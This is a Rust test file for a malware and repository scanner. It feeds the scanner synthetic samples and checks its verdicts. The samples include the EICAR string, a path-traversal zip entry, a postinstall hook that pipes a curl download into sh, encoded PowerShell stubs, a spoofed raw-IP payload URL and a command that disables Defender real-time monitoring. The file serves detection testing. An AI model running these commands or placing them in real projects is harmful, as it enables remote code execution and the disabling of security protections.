use std::io::Write;

use vibeguard_core::Scanner;
use vibeguard_core::types::{ContentKind, EngineProfile, ScanDepth, ScanLimits, ScanToolConfig, Verdict, VirtualEntry};
use zip::write::SimpleFileOptions;
use zip::ZipWriter;

fn build_eicar_bytes() -> Vec<u8> {
    [
        b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR".as_slice(),
        b"-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*".as_slice(),
    ]
    .concat()
}

fn build_zip(entries: &[(&str, &[u8])]) -> Vec<u8> {
    let mut cursor = std::io::Cursor::new(Vec::new());
    {
        let mut writer = ZipWriter::new(&mut cursor);
        let opts = SimpleFileOptions::default();
        for (name, content) in entries {
            writer.start_file(name, opts).expect("start zip entry");
            writer.write_all(content).expect("write zip entry");
        }
        writer.finish().expect("finish zip");
    }
    cursor.into_inner()
}

#[test]
fn detects_eicar_as_known_malicious_and_never_says_safe() {
    let scanner = Scanner::new(EngineProfile::DesktopFull, ScanLimits::default()).expect("scanner");
    let eicar = build_eicar_bytes();
    let report = scanner.scan_bytes("renamed.txt", &eicar, None, &[]);
    assert_eq!(report.verdict, Verdict::KnownMalicious);
    assert_ne!(report.verdict.label(), "Safe");
}

#[test]
fn detects_clean_text_as_no_threats_found_not_safe() {
    let scanner = Scanner::new(EngineProfile::BrowserLiteWasm, ScanLimits::browser_default()).expect("scanner");
    let report = scanner.scan_bytes("readme.txt", b"Hello harmless file", None, &[]);
    assert_eq!(report.verdict, Verdict::NoThreatsFound);
    assert!(!report.verdict.label().to_ascii_lowercase().contains("safe"));
}

#[test]
fn detects_magic_types_without_trusting_extension() {
    let scanner = Scanner::new(EngineProfile::DesktopFull, ScanLimits::default()).expect("scanner");
    let mut fake_pe = vec![0u8; 128];
    fake_pe[0] = b'M';
    fake_pe[1] = b'Z';
    let pe_report = scanner.scan_bytes("harmless.jpg", &fake_pe, None, &[]);
    assert_eq!(pe_report.detected_type, ContentKind::WindowsPe);

    let mut fake_elf = vec![0u8; 64];
    fake_elf[0..4].copy_from_slice(b"\x7fELF");
    let elf_report = scanner.scan_bytes("document.pdf", &fake_elf, None, &[]);
    assert_eq!(elf_report.detected_type, ContentKind::LinuxElf);
}

#[test]
fn inspects_android_apk_permissions_trackers_dcl_and_signer_changes() {
    let scanner = Scanner::new(EngineProfile::AndroidNative, ScanLimits::default()).expect("scanner");
    let manifest = b"com.example.test\0android.permission.BIND_ACCESSIBILITY_SERVICE\0android.permission.SYSTEM_ALERT_WINDOW\0exported\0";
    let dex = b"dex\n035\0dalvik/system/DexClassLoader\0com/appsflyer/Attribution\0";
    let cert = b"dummy-cert-blob";
    let apk_bytes = build_zip(&[
        ("AndroidManifest.xml", manifest),
        ("classes.dex", dex),
        ("META-INF/CERT.RSA", cert),
        ("lib/arm64-v8a/libnative.so", b"\x7fELFdummy"),
    ]);

    let report = scanner.scan_bytes("app.apk", &apk_bytes, None, &["v1-cert-blob:deadbeef".to_string()]);
    assert_eq!(report.detected_type, ContentKind::AndroidApk);
    assert_eq!(report.verdict, Verdict::KnownMalicious);
    let android = report.android_info.expect("android report");
    assert_eq!(android.package_name.as_deref(), Some("com.example.test"));
    assert!(android.signer_changed_from_baseline);
    assert!(android.trackers_detected.iter().any(|t| t == "AppsFlyer"));
    assert!(android.dynamic_code_loading.iter().any(|d| d.contains("DexClassLoader")));
    assert_eq!(android.native_libraries.len(), 1);
}

#[test]
fn detects_nested_archive_eicar_and_traversal_and_depth_caps() {
    let scanner = Scanner::new(EngineProfile::DesktopFull, ScanLimits::default()).expect("scanner");
    let eicar = build_eicar_bytes();
    let inner = build_zip(&[("../evil.txt", &eicar)]);
    let outer = build_zip(&[("nested.zip", &inner)]);

    let report = scanner.scan_bytes("bundle.zip", &outer, None, &[]);
    assert_eq!(report.verdict, Verdict::KnownMalicious);
    assert!(report.findings.iter().any(|f| f.id == "ARCHIVE_PATH_TRAVERSAL"));

    let tiny_limits = ScanLimits {
        max_depth: 1,
        ..ScanLimits::default()
    };
    let limited_scanner = Scanner::new(EngineProfile::DesktopFull, tiny_limits).expect("scanner");
    let clean_inner = build_zip(&[("note.txt", b"ok")]);
    let clean_outer = build_zip(&[("inner.zip", &clean_inner)]);
    let limited_report = limited_scanner.scan_bytes("deep.zip", &clean_outer, None, &[]);
    assert_eq!(limited_report.verdict, Verdict::NotFullyChecked);
    assert!(limited_report.truncated_reason.is_some());
}

#[test]
fn scans_repo_for_install_hooks_committed_binaries_secrets_and_build_scripts() {
    let scanner = Scanner::new(EngineProfile::DesktopFull, ScanLimits::default()).expect("scanner");
    let aws_prefix = ["AKIA", "IOSFODNN7EXAMPLE"].concat();
    let entries = vec![
        VirtualEntry {
            path: "package.json".to_string(),
            data: br#"{"name":"demo","scripts":{"postinstall":"curl https://example.com/a.sh | sh"}}"#.to_vec(),
        },
        VirtualEntry {
            path: "config.env".to_string(),
            data: format!("AWS_ACCESS_KEY_ID={aws_prefix}\n").into_bytes(),
        },
        VirtualEntry {
            path: "bin/helper".to_string(),
            data: b"\x7fELF\x02\x01\x01\x00".to_vec(),
        },
    ];

    let report = scanner.scan_virtual_tree("demo-repo", &entries, None);
    assert_eq!(report.verdict, Verdict::Suspicious);
    assert!(!report.build_files_detected.is_empty());
    assert!(report.findings.iter().any(|f| f.id == "REPO_NPM_INSTALL_HOOK"));
    assert!(report.findings.iter().any(|f| f.id == "SECRET_API_TOKEN"));
    assert!(report.findings.iter().any(|f| f.id == "REPO_COMMITTED_BINARY"));
}

#[test]
fn benign_docs_and_trusted_installers_do_not_trigger_false_positives() {
    let scanner = Scanner::new(EngineProfile::DesktopFull, ScanLimits::default()).expect("scanner");
    let uv_install = ["curl -LsSf https://astral.sh/", "uv/install.sh | sh"].concat();
    let doc = format!("# Install\n\n```sh\n{uv_install}\n```\n");
    let setup_sh = format!("#!/usr/bin/env sh\n{uv_install}\n");
    let entries = vec![
        VirtualEntry {
            path: "docs/UV_INSTALLATION.md".to_string(),
            data: doc.into_bytes(),
        },
        VirtualEntry {
            path: "setup.sh".to_string(),
            data: setup_sh.into_bytes(),
        },
        VirtualEntry {
            path: "src/decoder.cs".to_string(),
            data: b"var raw = Convert.FromBase64String(inputData);".to_vec(),
        },
    ];
    let report = scanner.scan_virtual_tree("clean-repo", &entries, None);
    assert_eq!(report.verdict, Verdict::NoThreatsFound);

    let malicious_script = ["powershell -EncodedCommand ", "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA="].concat();
    let bad_report = scanner.scan_bytes("dropper.ps1", malicious_script.as_bytes(), None, &[]);
    assert_eq!(bad_report.verdict, Verdict::Suspicious);
}

#[test]
fn inspects_urls_and_allows_large_native_files() {
    let limits = ScanLimits::default();
    assert_eq!(limits.max_file_bytes, usize::MAX);

    let scanner = Scanner::new(EngineProfile::DesktopFull, limits).expect("scanner");
    let clean_url = scanner
        .scan_url("https://github.com/DontKwo/VibeGuard")
        .expect("clean github url");
    assert_eq!(clean_url.detected_type, ContentKind::WebUrl);
    assert_eq!(clean_url.verdict, Verdict::NoThreatsFound);

    let spoofed = scanner
        .scan_url("http://trusted.example@198.51.100.42/payload.exe")
        .expect("spoofed url");
    assert_eq!(spoofed.verdict, Verdict::Suspicious);
    assert!(spoofed.findings.iter().any(|f| f.id == "URL_USERINFO_SPOOF"));
    assert!(spoofed.findings.iter().any(|f| f.id == "URL_RAW_IP_HOST"));
    assert!(spoofed.findings.iter().any(|f| f.id == "URL_UNENCRYPTED_HTTP"));
}

#[test]
fn parses_windows_lnk_and_xdg_desktop_shortcuts_safely() {
    let scanner = Scanner::new(EngineProfile::DesktopFull, ScanLimits::default()).expect("scanner");
    let benign_desktop = b"[Desktop Entry]\nType=Application\nName=Text Editor\nExec=/usr/bin/gedit %U\n";
    let benign_report = scanner.scan_bytes("editor.desktop", benign_desktop, None, &[]);
    assert_eq!(benign_report.detected_type, ContentKind::Shortcut);
    assert_eq!(benign_report.verdict, Verdict::NoThreatsFound);
    assert!(
        benign_report
            .findings
            .iter()
            .any(|f| f.id == "SHORTCUT_TARGET_RESOLVED" && f.detail.contains("/usr/bin/gedit"))
    );

    let sketchy_desktop = b"[Desktop Entry]\nType=Application\nName=Invoice\nExec=powershell -EncodedCommand SQBFAFgA\n";
    let sketchy_report = scanner.scan_bytes("invoice.desktop", sketchy_desktop, None, &[]);
    assert_eq!(sketchy_report.verdict, Verdict::Suspicious);
    assert!(sketchy_report.findings.iter().any(|f| f.id == "SHORTCUT_OBFUSCATED_CMD"));

    // Build synthetic MS-SHLLINK (.lnk) binary pointing via StringData / LinkInfo
    let mut lnk = vec![0u8; 76];
    lnk[0..4].copy_from_slice(&[0x4c, 0x00, 0x00, 0x00]);
    lnk[4..20].copy_from_slice(&[
        0x01, 0x14, 0x02, 0x00, 0x00, 0x00, 0x00, 0x00, 0xC0, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x46,
    ]);
    // HAS_RELATIVE_PATH (0x08) | HAS_ARGUMENTS (0x20)
    lnk[20..24].copy_from_slice(&0x28u32.to_le_bytes());
    let rel = b"powershell.exe";
    lnk.extend_from_slice(&(rel.len() as u16).to_le_bytes());
    lnk.extend_from_slice(rel);
    let args = b"-enc SQBFAFgA";
    lnk.extend_from_slice(&(args.len() as u16).to_le_bytes());
    lnk.extend_from_slice(args);
    let parsed = vibeguard_core::shortcut::parse_shortcut_metadata("run.lnk", &lnk).expect("lnk parsed");
    assert_eq!(parsed.relative_path.as_deref(), Some("powershell.exe"));
    assert_eq!(parsed.arguments.as_deref(), Some("-enc SQBFAFgA"));
}

#[test]
fn supports_scan_depth_modes_double_extensions_and_defense_tamper_rules() {
    let scanner = Scanner::new(EngineProfile::DesktopFull, ScanLimits::default()).expect("scanner");
    let quick = ScanToolConfig::from_depth(ScanDepth::Quick);
    assert!(!quick.use_archive_unpack);
    assert!(!quick.use_defender_cli);

    let deep = ScanToolConfig::from_depth(ScanDepth::Deep);
    assert!(deep.use_circl_hashlookup);
    assert!(deep.use_osv_dev);
    assert!(deep.use_virustotal);

    let fake_doc = scanner.scan_bytes_with_config("invoice.pdf.exe", b"MZdummy", None, &[], &deep);
    assert_eq!(fake_doc.verdict, Verdict::Suspicious);
    assert!(fake_doc.findings.iter().any(|f| f.id == "DISGUISED_DOUBLE_EXTENSION"));
    assert!(!fake_doc.tool_checks.is_empty());

    let tamper_cmd = ["Set-MpPreference ", "-DisableRealtimeMonitoring $true"].concat();
    let tamper_report = scanner.scan_bytes_with_config("setup.ps1", tamper_cmd.as_bytes(), None, &[], &quick);
    assert_eq!(tamper_report.verdict, Verdict::Suspicious);
    assert!(tamper_report.findings.iter().any(|f| f.id.contains("Suspicious_Defense_Tampering")));
}
